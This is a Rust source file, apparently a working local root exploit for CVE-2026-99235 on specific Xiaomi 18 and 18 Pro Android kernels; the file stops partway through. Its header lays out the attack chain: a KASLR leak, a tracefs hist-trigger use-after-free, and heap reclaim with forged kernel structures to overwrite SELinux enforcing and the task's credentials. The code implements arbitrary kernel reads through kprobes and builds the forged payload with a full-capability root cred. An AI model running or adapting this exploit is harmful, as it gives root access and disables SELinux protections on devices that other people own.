//! CVE-2026-99235 shell-only (uid 2000) temporary root for Xiaomi 18 Pro
//! (hongkong / M610BB) on the exact 6.18.21 g805aa6 kernel and Xiaomi 18
//! (venice / M261DB) on the exact 6.18.21 gc3cd730ba182 kernel. Default cargo
//! build targets hongkong; `--features venice` targets venice's release,
//! kallsyms constants, embedded profile and guard cleanup KO.
//! Derived from Yunnijian/CVE-2026-99235 (MPL-2.0), itself based on
//! Aoki-Shinshi/CVE-2026-99235.  Authorized research on a self-owned device.
//!
//! Clean 6.18 guard chain (default no-arg `--all`):
//!   0. KASLR slide via the embedded W61821T CVE-2026-98499 Wacom serial
//!      OOB-read anchor (uhid_device.worker.func leak) and target profile.
//!   1. In-process 99163 synth-string hist read verifies the slide
//!      (`trace_event_reg-4` KCFI word 0xff9baec2, `selinux_state` low byte,
//!      init_task/init_cred) and locates the current task.
//!   2. tracefs 0666: H1 named hist on power/suspend_resume, H2 hist on
//!      kmem/rss_stat with onmatch synth action.  Deleting H1 frees its
//!      hist_trigger_data (kmalloc-2048); deleting H2 makes
//!      unregister_field_var_hists() dereference the dangling H1->event_file.
//!   3. The freed 2024-byte slot is reclaimed with an AF_UNIX SOCK_DGRAM skb
//!      payload (1600 B -> kmalloc-2048) forging trace_event_file,
//!      trace_event_call, trace_event_class and tracepoint.  The real
//!      CFI-compatible trace_event_reg() (hash 0xff9baec2) drives
//!      tracepoint_probe_unregister() -> __static_call_update(), yielding
//!      one controlled 8-byte write: *(u64*)tp->static_call_key = tp->iterator.
//!   4. The 99163 read-back confirms every forged field before H2 is deleted.
//!   5. 6.18 has no ok_to_free_tracepoints gate, so each write uses a
//!      dedicated guard synthetic event (real tp_probes array at tp->funcs);
//!      the forged tracepoint reuses it with class->probe=NULL so RCU frees
//!      only the real guard array.  Writes:
//!        E: selinux_state.enforcing = 0
//!        B: task->real_cred = fake cred in payload
//!        C: task->cred      = fake cred (uid 0, full caps)
//!      Then the embedded guard_cleanup.ko zeroes each guard tp->funcs,
//!      guard triggers/events are removed, and the KO unloads itself.
//!   6. Official KernelSU v3.3.2 manager's own libksud.so runs
//!      `late-load --kmi android17-6.18 --allow-shell --package-name me.weishu.kernelsu`.
//!      Its policy reload restores Enforcing; the driver then exits
//!      immediately with `_exit(0)` so no post-load SELinux-checked syscall
//!      runs under the remapped fake-cred SID.  Host scripts verify
//!      /proc/modules, enforce, su and tracefs residue afterwards.
//!
//! Usage: cve99235-hongkong [--all|--leak|--readtest|--reclaim-test|--kr64|...]
//!        (no args = embedded KASLR leak + full clean guard chain)
//! Exit:  0 success; 1 usage/preflight arg error; 2 bad slide/leak; 3 prep fail;
//!        70 kernel release mismatch / manager ksud missing; 71/72 late-load fail.
//! Options: --full-verify is always on; --timing, --slow-walk, --ksud <path>,
//!          --manager-pkg <pkg>, --kmi <kmi>, --ko <path> are explicit CLI
//!          options (no CVE99235_* environment configuration).

use std::ffi::CString;
use std::fs::{self, OpenOptions};
use std::io::Write;
use std::os::fd::FromRawFd;
use std::os::unix::fs::OpenOptionsExt;
use std::os::unix::io::AsRawFd;
use std::os::unix::net::UnixDatagram;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::OnceLock;
use std::time::{Duration, Instant};

static TIMING: AtomicBool = AtomicBool::new(false);
static SLOW_WALK: AtomicBool = AtomicBool::new(false);
static KSUD_OVERRIDE: OnceLock<String> = OnceLock::new();
static MANAGER_PKG_OVERRIDE: OnceLock<String> = OnceLock::new();
static KMI_OVERRIDE: OnceLock<String> = OnceLock::new();
static KO_OVERRIDE: OnceLock<String> = OnceLock::new();

fn ksud_override() -> Option<&'static str> {
    KSUD_OVERRIDE.get().map(String::as_str).filter(|s| !s.is_empty())
}

fn manager_package() -> String {
    MANAGER_PKG_OVERRIDE
        .get()
        .filter(|s| !s.is_empty())
        .cloned()
        .unwrap_or_else(|| "me.weishu.kernelsu".to_string())
}

fn kmi_name() -> String {
    KMI_OVERRIDE
        .get()
        .filter(|s| !s.is_empty())
        .cloned()
        .unwrap_or_else(|| "android17-6.18".to_string())
}

fn ko_path_override() -> Option<&'static str> {
    KO_OVERRIDE.get().map(String::as_str).filter(|s| !s.is_empty())
}

/* ---------------- target constants (hongkong g805aa6 / venice gc3cd7) ---------------- */
const TR: &str = "/sys/kernel/tracing";
const POW: &str = "/sys/kernel/tracing/events/power/suspend_resume/trigger";
const RSS: &str = "/sys/kernel/tracing/events/kmem/rss_stat/trigger";
const SYN: &str = "/sys/kernel/tracing/synthetic_events";
const TRACE: &str = "/sys/kernel/tracing/trace";
const ENABLE: &str = "/sys/kernel/tracing/events/kmem/rss_stat/enable";
const TON: &str = "/sys/kernel/tracing/tracing_on";
const KPROBE_EVENTS: &str = "/sys/kernel/tracing/kprobe_events";
const KPROBE_NAME: &str = "lsp99235";
const KPROBE_DIR: &str = "/sys/kernel/tracing/events/kprobes/lsp99235";
const KPROBE_GETTID: i64 = 178;
const KO: &str = "/data/local/tmp/hb-manager-patched.ko";
/* All binary assets are produced from source by build.py and passed as
 * absolute paths to rustc; no prebuilt binaries live in the source tree. */
const W61821T: &[u8] = include_bytes!(env!("CVE99235_ORACLE_ASSET"));
const EMBEDDED_PROFILE: &[u8] = include_bytes!(env!("CVE99235_TARGET_PROFILE"));
const GUARD_CLEANUP_KO: &[u8] = include_bytes!(env!("CVE99235_GUARD_KO"));
/* Release, kernel symbol addresses and target layout constants are generated
 * from the target profile by build.py; the profile is the single target
 * authority and no Cargo feature or source edit is needed for a new target. */
include!(env!("CVE99235_TARGET_CONSTANTS"));

/* trace_event_file / call / class / event_trigger_data offsets */
const TEF_CALL: u64 = 0x10;
const TEF_TR: u64 = 0x28;
const TEF_TRIGGERS: u64 = 0x38;
const EVD_LIST: u64 = 0x40;
const EVD_PRIV: u64 = 0x30;
const EVD_CMDOPS: u64 = 0x18;
const EVD_NAMED: u64 = 0x58;
const EVD_NAME: u64 = 0x50;
const HTD_FILE: u64 = 0xE0;
const TEC_CLASS: u64 = 0x10;
const TCLASS_SYSTEM: u64 = 0x0;

const KEV: &str = "hbv";

extern "C" {
    fn mmap(addr: *mut u8, len: usize, prot: i32, flags: i32, fd: i32, off: i64) -> *mut u8;
    fn munmap(addr: *mut u8, len: usize) -> i32;
    fn sched_setaffinity(pid: i32, cpusetsize: usize, mask: *const u8) -> i32;
    fn setsockopt(fd: i32, level: i32, name: i32, val: *const i32, len: u32) -> i32;
    fn fork() -> i32;
    fn setsid() -> i32;
    fn dup2(old: i32, new: i32) -> i32;
    fn pause() -> i32;
    fn dlopen(path: *const u8, flags: i32) -> *mut u8;
    fn dlsym(handle: *mut u8, name: *const u8) -> *mut u8;
    fn _exit(code: i32) -> !;
    fn memfd_create(name: *const std::os::raw::c_char, flags: u32) -> i32;
    fn syscall(num: i64, ...) -> i64;
    fn uname(buf: *mut u8) -> i32;
}

#[derive(Clone, Copy)]
struct Ctx {
    slide: u64,
    safe_funcs: Option<u64>,
}
impl Ctx {
    fn rt(&self, link: u64) -> u64 {
        link.wrapping_add(self.slide)
    }
}

#[derive(Clone)]
struct Guard {
    name: String,
    tp: u64,
    funcs: u64,
}

/* ---------------- tracefs helpers ---------------- */
fn wf(path: &str, s: &str) {
    if let Ok(mut f) = OpenOptions::new().write(true).open(path) {
        let _ = f.write_all(s.as_bytes());
    }
}
fn wf_trunc(path: &str, s: &str) {
    if let Ok(mut f) = OpenOptions::new()
        .write(true)
        .custom_flags(0x200 /* O_TRUNC */)
        .open(path)
    {
        let _ = f.write_all(s.as_bytes());
    }
}
fn rf(path: &str) -> Vec<u8> {
    fs::read(path).unwrap_or_default()
}

fn pin_cpu(cpu: usize) {
    let mut mask = [0u8; 128];
    mask[cpu / 8] |= 1 << (cpu % 8);
    unsafe {
        sched_setaffinity(0, mask.len(), mask.as_ptr());
    }
}

fn fire_page() {
    unsafe {
        let p = mmap(std::ptr::null_mut(), 0x1000, 1 | 2, 0x02 | 0x20, -1, 0);
        if p as isize != -1 {
            *p = 1;
            munmap(p, 0x1000);
        }
    }
}

/* ---------------- persistent kprobe reader (shell-usable on hongkong) ----------------
 * kprobe_events is mode 0777 and accepts writes opened without O_TRUNC, while
 * dynamic_events is root-only. We create a private kprobe on
 * __arm64_sys_gettid whose fetcharg dereferences its second syscall argument,
 * soft-enable it through an rss_stat enable_event trigger (the event's own
 * enable/filter files are root-only), then batch arbitrary qword reads as
 * gettid syscalls followed by one trace read. The probe is removed before any
 * handoff; the slow 99163 reader remains as a fallback. */
static KPROBE_READY: AtomicBool = AtomicBool::new(false);
static KPROBE_FALLBACKS: AtomicUsize = AtomicUsize::new(0);

fn find_subslice(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() {
        return Some(0);
    }
    haystack.windows(needle.len()).position(|w| w == needle)
}

fn kprobe_probe_present() -> bool {
    let text = String::from_utf8_lossy(&rf(KPROBE_EVENTS)).into_owned();
    let pat = format!(":kprobes/{KPROBE_NAME} ");
    text.lines().any(|line| line.contains(&pat))
}

fn kprobe_enabled_state() -> String {
    String::from_utf8_lossy(&rf(&format!("{KPROBE_DIR}/enable")))
        .trim()
        .to_string()
}

fn kprobe_cleanup_all() {
    /* Best-effort cleanup of both trigger pair and probe, usable for stale
     * state at startup and for shutdown after the exploit. */
    let _ = wf_ok(RSS, &format!("!enable_event:kprobes:{KPROBE_NAME}"));
    let _ = wf_ok(RSS, &format!("!disable_event:kprobes:{KPROBE_NAME}"));
    if kprobe_probe_present() {
        let saved_en = String::from_utf8_lossy(&rf(ENABLE)).trim().to_string();
        let saved_ton = String::from_utf8_lossy(&rf(TON)).trim().to_string();
        let _ = wf_ok(RSS, &format!("disable_event:kprobes:{KPROBE_NAME}"));
        wf(ENABLE, "1\n");
        wf(TON, "1\n");
        fire_page();
        wf(TON, "0\n");
        wf(ENABLE, "0\n");
        let _ = wf_ok(RSS, &format!("!disable_event:kprobes:{KPROBE_NAME}"));
        if !saved_ton.is_empty() {
            wf(TON, &format!("{saved_ton}\n"));
        }
        if !saved_en.is_empty() {
            wf(ENABLE, &format!("{saved_en}\n"));
        }
    }
    for _ in 0..5 {
        if !kprobe_probe_present() {
            break;
        }
        let _ = wf_ok(KPROBE_EVENTS, &format!("-:kprobes/{KPROBE_NAME}\n"));
        std::thread::sleep(Duration::from_millis(20));
    }
    let _ = wf_ok(RSS, &format!("!enable_event:kprobes:{KPROBE_NAME}"));
    let _ = wf_ok(RSS, &format!("!disable_event:kprobes:{KPROBE_NAME}"));
    wf_trunc(TRACE, "");
}

fn kprobe_init() -> Result<(), String> {
    if KPROBE_READY.load(Ordering::SeqCst) {
        return Ok(());
    }
    kprobe_cleanup_all();
    wf_ok(
        KPROBE_EVENTS,
        &format!("p:kprobes/{KPROBE_NAME} __arm64_sys_gettid v=+0(+8(%x0)):x64\n"),
    )
    .map_err(|_| "kprobe_events create failed".to_string())?;
    if wf_ok(RSS, &format!("enable_event:kprobes:{KPROBE_NAME}")).is_err() {
        kprobe_cleanup_all();
        return Err("kprobe enable_event trigger failed".into());
    }
    let saved_en = String::from_utf8_lossy(&rf(ENABLE)).trim().to_string();
    let saved_ton = String::from_utf8_lossy(&rf(TON)).trim().to_string();
    wf(ENABLE, "1\n");
    wf(TON, "1\n");
    fire_page();
    wf(TON, "0\n");
    wf(ENABLE, "0\n");
    let _ = wf_ok(RSS, &format!("!enable_event:kprobes:{KPROBE_NAME}"));
    if !saved_ton.is_empty() {
        wf(TON, &format!("{saved_ton}\n"));
    }
    if !saved_en.is_empty() {
        wf(ENABLE, &format!("{saved_en}\n"));
    }
    let en = kprobe_enabled_state();
    if !en.starts_with('1') {
        kprobe_cleanup_all();
        return Err(format!("kprobe event not enabled (state={en:?})"));
    }
    wf_trunc(TRACE, "");
    KPROBE_READY.store(true, Ordering::SeqCst);
    Ok(())
}

fn kprobe_shutdown() {
    KPROBE_READY.store(false, Ordering::SeqCst);
    kprobe_cleanup_all();
}

fn parse_kprobe_values(data: &[u8], pid: u32) -> Vec<u64> {
    let needle = format!(": {KPROBE_NAME}: ");
    let needle = needle.as_bytes();
    let pid_pat = format!("-{pid}");
    let pid_pat = pid_pat.as_bytes();
    let mut out = Vec::new();
    for line in data.split(|&b| b == b'\n') {
        let Some(pos) = find_subslice(line, needle) else {
            continue;
        };
        let prefix = &line[..pos];
        let mut mine = false;
        let mut start = 0usize;
        while start < prefix.len() {
            let Some(rel) = find_subslice(&prefix[start..], pid_pat) else {
                break;
            };
            let p = start + rel;
            let after = p + pid_pat.len();
            if after >= prefix.len() || matches!(prefix[after], b' ' | b'\t' | b'[') {
                mine = true;
                break;
            }
            start = p + 1;
        }
        if !mine {
            continue;
        }
        let rest = &line[pos..];
        let Some(vpos) = find_subslice(rest, b"v=0x") else {
            continue;
        };
        let hex_start = vpos + 4;
        let hex_end = rest[hex_start..]
            .iter()
            .position(|b| !b.is_ascii_hexdigit())
            .map(|x| hex_start + x)
            .unwrap_or(rest.len());
        if let Ok(s) = std::str::from_utf8(&rest[hex_start..hex_end]) {
            if let Ok(v) = u64::from_str_radix(s, 16) {
                out.push(v);
            }
        }
    }
    out
}

fn kprobe_read_many(addrs: &[u64]) -> Result<Vec<u64>, String> {
    let want = addrs.len();
    if want == 0 {
        return Ok(Vec::new());
    }
    let pid = std::process::id();
    let mut last = String::new();
    for attempt in 0..4 {
        let saved_ton = String::from_utf8_lossy(&rf(TON)).trim().to_string();
        wf_trunc(TRACE, "");
        wf(TON, "1\n");
        for &a in addrs {
            unsafe {
                syscall(KPROBE_GETTID, 0i64, a as i64);
            }
        }
        wf(TON, "0\n");
        let data = rf(TRACE);
        if saved_ton == "1" {
            wf(TON, "1\n");
        }
        let vals = parse_kprobe_values(&data, pid);
        if vals.len() >= want {
            return Ok(vals.into_iter().take(want).collect());
        }
        last = format!("got {}/{} records", vals.len(), want);
        if attempt < 3 {
            std::thread::sleep(Duration::from_millis(20));
        }
    }
    Err(format!("kprobe read failed: {last}"))
}

fn kprobe_kr_batch(addrs: &[u64; 9]) -> Result<[Vec<u8>; 9], String> {
    /* Field 0 may need 9 suffix bytes for compare_window(); fields 1..8
     * need at most 8, which one qword already provides. */
    let mut req = [0u64; 10];
    req[0] = addrs[0];
    req[1] = addrs[0].wrapping_add(8);
    for i in 1..9 {
        req[1 + i] = addrs[i];
    }
    let vals = kprobe_read_many(&req)?;
    let mut out: [Vec<u8>; 9] = Default::default();
    let mut b0 = [0u8; 16];
    b0[..8].copy_from_slice(&vals[0].to_le_bytes());
    b0[8..].copy_from_slice(&vals[1].to_le_bytes());
    let len0 = b0.iter().position(|&x| x == 0).unwrap_or(16);
    out[0] = b0[..len0].to_vec();
    for i in 1..9 {
        let b = vals[1 + i].to_le_bytes();
        let len = b.iter().position(|&x| x == 0).unwrap_or(8);
        out[i] = b[..len].to_vec();
    }
    Ok(out)
}

/* ---------------- 99163 kernel read, in-process (no forks) ---------------- */
fn kr_batch_slow(addrs: &[u64; 9]) -> Result<[Vec<u8>; 9], String> {
    let saved_en = String::from_utf8_lossy(&rf(ENABLE)).trim().to_string();
    let saved_ton = String::from_utf8_lossy(&rf(TON)).trim().to_string();

    wf(SYN, "!hbv");
    wf(
        SYN,
        "hbv char[] s0 char[] s1 char[] s2 char[] s3 char[] s4 \
         char[] s5 char[] s6 char[] s7 char[] s8",
    );
    wf(RSS, "enable_event:synthetic:hbv");
    let mut hist = String::from("hist:keys=common_pid");
    for (i, a) in addrs.iter().enumerate() {
        hist.push_str(&format!(":p{i}=0x{a:x}"));
    }
    hist.push_str(":onmatch(kmem.rss_stat).hbv(");
    for i in 0..9 {
        hist.push_str(&format!("{}$p{i}", if i == 0 { "" } else { "," }));
    }
    hist.push_str(&format!(") if common_pid == {}", std::process::id()));
    wf(RSS, &hist);

    wf_trunc(TRACE, "");
    wf(ENABLE, "1\n");
    wf(TON, "1\n");
    fire_page();
    wf(ENABLE, "0\n");
    wf(TON, "0\n");

    let data = rf(TRACE);
    let marker = b"hbv: ";
    let mut out: Option<[Vec<u8>; 9]> = None;
    if let Some(pos) = data.windows(marker.len()).rposition(|w| w == marker) {
        let line = &data[pos + marker.len()..];
        let mut fields: [Vec<u8>; 9] = Default::default();
        let mut ok = true;
        if line.starts_with(b"s0=") {
            let mut p = 3usize;
            for i in 0..9 {
                let end;
                if i < 8 {
                    let sep = format!(" s{}=", i + 1);
                    match line[p..]
                        .windows(sep.len())
                        .position(|w| w == sep.as_bytes())
                    {
                        Some(q) => {
                            end = p + q;
                            fields[i] = line[p..end].to_vec();
                            p = end + sep.len();
                        }
                        None => {
                            ok = false;
                            break;
                        }
                    }
                } else {
                    end = line[p..]
                        .iter()
                        .position(|&b| b == b'\n')
                        .map(|q| p + q)
                        .unwrap_or(line.len());
                    fields[i] = line[p..end].to_vec();
                }
            }
        } else {
            ok = false;
        }
        if ok {
            out = Some(fields);
        }
    }

    /* cleanup: remove triggers, disable the synth tracepoint, remove event */
    wf(RSS, "!enable_event:synthetic:hbv");
    wf(RSS, &format!("!{hist}"));
    wf(ENABLE, "1\n");
    wf(TON, "1\n");
    wf(RSS, "disable_event:synthetic:hbv");
    fire_page();
    wf(ENABLE, "0\n");
    wf(TON, "0\n");
    wf(RSS, "!disable_event:synthetic:hbv");
    wf(SYN, "!hbv");
    if !saved_en.is_empty() {
        wf(ENABLE, &format!("{saved_en}\n"));
    }
    if !saved_ton.is_empty() {
        wf(TON, &format!("{saved_ton}\n"));
    }

    out.ok_or_else(|| "no hbv event".to_string())
}

fn kr_batch(addrs: &[u64; 9]) -> Result<[Vec<u8>; 9], String> {
    if KPROBE_READY.load(Ordering::Relaxed) {
        match kprobe_kr_batch(addrs) {
            Ok(v) => return Ok(v),
            Err(e) => {
                let n = KPROBE_FALLBACKS.fetch_add(1, Ordering::Relaxed);
                if n < 4 {
                    eprintln!("kprobe kr_batch fallback to 99163: {e}");
                }
            }
        }
    }
    kr_batch_slow(addrs)
}

fn kr64(a: u64) -> Result<u64, String> {
    if KPROBE_READY.load(Ordering::Relaxed) {
        match kprobe_read_many(&[a]) {
            Ok(v) if !v.is_empty() => return Ok(v[0]),
            Ok(_) => {}
            Err(e) => {
                let n = KPROBE_FALLBACKS.fetch_add(1, Ordering::Relaxed);
                if n < 4 {
                    eprintln!("kprobe kr64 fallback to 99163: {e}");
                }
            }
        }
    }
    let mut addrs = [0u64; 9];
    for (i, x) in addrs.iter_mut().enumerate() {
        *x = a.wrapping_add(i as u64);
    }
    let mut last = String::new();
    for _ in 0..4 {
        match kr_batch_slow(&addrs) {
            Ok(s) => {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                return Ok(v);
            }
            Err(e) => {
                last = e;
                std::thread::sleep(std::time::Duration::from_millis(20));
            }
        }
    }
    Err(last)
}

fn read_bytes(addr: u64, out: &mut [u8]) -> Result<(), String> {
    let mut base = 0usize;
    while base < out.len() {
        let n = (out.len() - base).min(9);
        let mut addrs = [0u64; 9];
        for i in 0..9 {
            addrs[i] = addr + (base + i) as u64;
        }
        let s = kr_batch(&addrs)?;
        for i in 0..n {
            out[base + i] = s[i].first().copied().unwrap_or(0);
        }
        base += n;
    }
    Ok(())
}

fn read_cstr(addr: u64) -> Result<Vec<u8>, String> {
    let addrs = [addr; 9];
    let s = kr_batch(&addrs)?;
    Ok(s[0].clone())
}

fn guard_match_node(ctx: &Ctx, node: u64, name: &str) -> Result<Option<Guard>, String> {
    let namep = match kr64(node + 0x20) {
        Ok(v) => v,
        Err(_) => return Ok(None),
    };
    if namep == 0 || (namep >> 48) != 0xffff {
        return Ok(None);
    }
    let buf = match read_cstr(namep) {
        Ok(v) => v,
        Err(_) => return Ok(None),
    };
    if buf != name.as_bytes() {
        return Ok(None);
    }
    let tp = kr64(node + 0x108)?;
    let funcs = kr64(tp + 0x38)?;
    if funcs == 0 {
        return Err("guard tracepoint has no funcs".into());
    }
    eprintln!("guard={name} tp=0x{tp:x} funcs=0x{funcs:x}");
    Ok(Some(Guard {
        name: name.to_string(),
        tp,
        funcs,
    }))
}

fn create_guard_funcs(ctx: &Ctx, tag: &str) -> Result<Guard, String> {
    let name = format!("cc_g_{}_{}", std::process::id(), tag);
    wf_ok(SYN, &format!("{name} u64 val")).map_err(|_| "guard synth create failed")?;
    wf_ok(RSS, &format!("enable_event:synthetic:{name}")).map_err(|_| "guard synth enable failed")?;
    let head = ctx.rt(L_DYN_EVENT_LIST);
    /* Linux 6.18 dyn_event_add() links new events at the tail. Walk backwards
     * from head.prev so a freshly created guard is found in ~5 reads instead
     * of scanning all preceding dyn_events from head.next (old 62..92 reads). */
    if let Ok(tail) = kr64(head + 8) {
        let mut node = tail;
        for _ in 0..64 {
            if node == head || (node >> 48) != 0xffff {
                break;
            }
            if let Some(g) = guard_match_node(ctx, node, &name)? {
                return Ok(g);
            }
            match kr64(node + 8) {
                Ok(prev) => node = prev,
                Err(_) => break,
            }
        }
    }
    /* Fallback: original forward scan from head.next, in case a concurrent
     * dyn_event was linked behind our guard. */
    let mut node = kr64(head)?;
    for _ in 0..64 {
        if node == head || (node >> 48) != 0xffff {
            break;
        }
        if let Some(g) = guard_match_node(ctx, node, &name)? {
            return Ok(g);
        }
        node = kr64(node)?;
    }
    Err("guard synth event not found".into())
}

fn compare_window(v0: u64, v1: u8, s: &[Vec<u8>; 9]) -> bool {
    let mut exp = [0u8; 9];
    exp[..8].copy_from_slice(&v0.to_le_bytes());
    exp[8] = v1;
    for i in 0..9 {
        let rest = &exp[i..];
        let actual = &s[i];
        if let Some(z) = rest.iter().position(|&b| b == 0) {
            if actual.len() != z || actual[..z] != rest[..z] {
                return false;
            }
        } else if actual.len() < rest.len() || actual[..rest.len()] != *rest {
            return false;
        }
    }
    true
}

/// verify a 9-byte window at T (v0 at T-8, v1 at T)
fn kv(t: u64, v0: u64, v1: u8) -> bool {
    let mut addrs = [0u64; 9];
    for (i, x) in addrs.iter_mut().enumerate() {
        *x = t.wrapping_sub(8).wrapping_add(i as u64);
    }
    for _ in 0..4 {
        if let Ok(s) = kr_batch(&addrs) {
            return compare_window(v0, v1, &s);
        }
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    false
}

fn kvp(tag: &str, t: u64, v0: u64, v1: u8) -> bool {
    let r = kv(t, v0, v1);
    eprint!(" {tag}={}", r as u8);
    r
}

/* ---------------- payload ---------------- */
#[derive(Clone, Copy, Default)]
struct OldCred {
    ptr: u64,
    security: u64,
    user: u64,
    user_ns: u64,
    ucounts: u64,
    group: u64,
}

fn p64(b: &mut [u8], off: usize, v: u64) {
    b[off..off + 8].copy_from_slice(&v.to_le_bytes());
}
fn p32(b: &mut [u8], off: usize, v: u32) {
    b[off..off + 4].copy_from_slice(&v.to_le_bytes());
}

fn build_payload(
    ctx: &Ctx,
    pay: u64,
    h3t: u64,
    t: u64,
    v: u64,
    old: &OldCred,
    with_cred: bool,
    sec_blob: &[u8],
) -> Vec<u8> {
    let mut b = vec![0u8; 1600];
    let g = ctx.rt(L_GLOBAL);
    p64(&mut b, 0x0E0, pay + 0x100); /* hist_data->event_file */
    /* fake trace_event_file @0x100 */
    p64(&mut b, 0x110, pay + 0x200);
    p64(&mut b, 0x128, g);
    p64(&mut b, 0x138, h3t + EVD_LIST);
    p64(&mut b, 0x140, h3t + EVD_LIST);
    p32(&mut b, 0x148, 0x61); /* ENABLED | SOFT_DISABLED | TRIGGER_MODE */
    p32(&mut b, 0x154, 1); /* sm_ref */
    p32(&mut b, 0x158, 1); /* tm_ref */
    /* fake trace_event_call @0x200 */
    p64(&mut b, 0x210, pay + 0x300);
    p64(&mut b, 0x218, pay + 0x580);
    p32(&mut b, 0x258, 0x10); /* TRACE_EVENT_FL_TRACEPOINT: call.flags @0x58 on 6.18 */
    /* fake class @0x300 */
    p64(&mut b, 0x300, pay + 0x540); /* system "zzz" */
    p64(&mut b, 0x308, if ctx.safe_funcs.is_some() { 0 } else { pay + 0x5F0 }); /* probe */
    p64(&mut b, 0x318, ctx.rt(L_TE_REG)); /* reg */
    p64(&mut b, 0x330, pay + 0x3A0); /* fields list */
    p64(&mut b, 0x338, pay + 0x3A0);
    /* fake ftrace_event_field "val" @0x3A0 */
    p64(&mut b, 0x3A0, pay + 0x330);
    p64(&mut b, 0x3A8, pay + 0x330);
    p64(&mut b, 0x3B0, pay + 0x560); /* name "val" */
    p64(&mut b, 0x3B8, pay + 0x570); /* type "int" */
    p32(&mut b, 0x3C0, 0);
    p32(&mut b, 0x3C4, 16);
    p32(&mut b, 0x3C8, 4);
    p32(&mut b, 0x3CC, 1);
    p32(&mut b, 0x3D0, 0);
    /* fake tracepoint @0x580 */
    p64(&mut b, 0x580, pay + 0x520); /* name "qqq" */
    p64(&mut b, 0x598, t); /* static_call_key */
    p64(&mut b, 0x5A8, v); /* iterator */
    p64(&mut b, 0x5B8, ctx.safe_funcs.unwrap_or(pay + 0x10)); /* funcs array */
    p64(&mut b, 0x5C0, pay + 0x600); /* fake tracepoint_ext */
    b[0x610] = 1; /* faultable: release_probes uses call_rcu_tasks_trace */
    p64(&mut b, 0x620, 0xAAAAAAAAAAAAAAAAu64); /* scratch sentinel */
    /* fake funcs array @0x10 */
    p64(&mut b, 0x010, pay + 0x5F0);
    p64(&mut b, 0x018, pay + 0x100);
    p32(&mut b, 0x020, 0);
    p64(&mut b, 0x028, 0);
    b[0x520..0x524].copy_from_slice(b"qqq\0");
    b[0x540..0x544].copy_from_slice(b"zzz\0");
    b[0x560..0x564].copy_from_slice(b"val\0");
    b[0x570..0x574].copy_from_slice(b"int\0");
    if with_cred {
        p64(&mut b, CRED_OFF + 0x00, 4); /* usage */
        p64(&mut b, CRED_OFF + 0x30, CAPFULL);
        p64(&mut b, CRED_OFF + 0x38, CAPFULL);
        p64(&mut b, CRED_OFF + 0x40, CAPFULL);
        p64(&mut b, CRED_OFF + 0x48, CAPFULL);
        p64(&mut b, CRED_OFF + 0x50, CAPFULL);
        p64(&mut b, CRED_OFF + 0x80, if sec_blob.is_empty() { old.security } else { pay + 0x4C0 });
        if !sec_blob.is_empty() {
            b[0x4C0..0x4C0 + sec_blob.len()].copy_from_slice(sec_blob);
        }
        p64(&mut b, CRED_OFF + 0x88, old.user);
        p64(&mut b, CRED_OFF + 0x90, old.user_ns);
        p64(&mut b, CRED_OFF + 0x98, old.ucounts);
        p64(&mut b, CRED_OFF + 0xA0, old.group);
    }
    b
}

fn verify_slot(ctx: &Ctx, pay: u64, h3t: u64, t: u64, v: u64, old: &OldCred, with_cred: bool, sec_blob: &[u8]) -> bool {
    let g = ctx.rt(L_GLOBAL);
    let mut ok = true;
    /* Full field read-back is unconditional: there is no environment toggle
     * that can weaken the pre-fire verification contract. */
    ok &= kvp("ef", pay + 0x0E8, pay + 0x100, 0);
    ok &= kvp("call", pay + 0x118, pay + 0x200, 0);
    ok &= kvp("tr", pay + 0x130, g, 0);
    ok &= kvp("trig", pay + 0x140, h3t + EVD_LIST, ((h3t + EVD_LIST) & 0xff) as u8);
    ok &= kvp("tp", pay + 0x220, pay + 0x580, 0);
    ok &= kvp("flag", pay + 0x260, 0x10, 0);
    ok &= kvp("fileflags", pay + 0x150, 0x61, 0);
    ok &= kvp("probe", pay + 0x310, if ctx.safe_funcs.is_some() { 0 } else { pay + 0x5F0 }, 0);
    ok &= kvp("reg", pay + 0x320, ctx.rt(L_TE_REG), 0);
    ok &= kvp("sckey", pay + 0x5A0, t, 0);
    ok &= kvp("iter", pay + 0x5B0, v, 0);
    ok &= kvp("funcs", pay + 0x5C0, ctx.safe_funcs.unwrap_or(pay + 0x10), 0);
    ok &= kvp("ext", pay + 0x5C8, pay + 0x600, 0);
    ok &= kvp("faultable", pay + 0x618, 1, 0);
    ok &= kvp("scratch0", pay + 0x628, 0xAAAAAAAAAAAAAAAAu64, 0);
    ok &= kvp("arr", pay + 0x18, pay + 0x5F0, ((pay + 0x100) & 0xff) as u8);
    if with_cred {
        ok &= kvp("usage", pay + CRED_OFF as u64 + 0x08, 4, 0);
        ok &= kvp("uid", pay + CRED_OFF as u64 + 0x10, 0, 0);
        ok &= kvp("euid", pay + CRED_OFF as u64 + 0x20, 0, 0);
        ok &= kvp("fsuid", pay + CRED_OFF as u64 + 0x28, 0, 0);
        ok &= kvp("capperm", pay + CRED_OFF as u64 + 0x40, CAPFULL, 0xff);
        ok &= kvp("capeff", pay + CRED_OFF as u64 + 0x48, CAPFULL, 0xff);
        let sec = if sec_blob.is_empty() { old.security } else { pay + 0x4C0 };
        ok &= kvp("sec", pay + CRED_OFF as u64 + 0x88, sec, (old.user & 0xff) as u8);
        ok &= kvp("user", pay + CRED_OFF as u64 + 0x90, old.user, (old.user_ns & 0xff) as u8);
        ok &= kvp("ns", pay + CRED_OFF as u64 + 0x98, old.user_ns, (old.ucounts & 0xff) as u8);
        ok &= kvp("ucounts", pay + CRED_OFF as u64 + 0xA0, old.ucounts, (old.group & 0xff) as u8);
        ok &= kvp("grp", pay + CRED_OFF as u64 + 0xA8, old.group, 0);
    }
    eprintln!();
    ok
}

/* ---------------- walks ---------------- */
fn named_h1(ctx: &Ctx) -> Result<u64, String> {
    let head = ctx.rt(L_NAMED);
    let mut node = kr64(head)?;
    for _ in 0..24 {
        if node == head || (node >> 48) != 0xffff {
            break;
        }
        let td = node.wrapping_sub(EVD_NAMED);
        let namep = kr64(td + EVD_NAME)?;
        if namep == 0 {
            return Err("named trigger without name".into());
        }
        let mut addrs = [0u64; 9];
        for (i, x) in addrs.iter_mut().enumerate() {
            *x = namep.wrapping_add(i as u64);
        }
        let s = kr_batch(&addrs)?;
        let name: Vec<u8> = s.iter().map(|f| f.first().copied().unwrap_or(0)).collect();
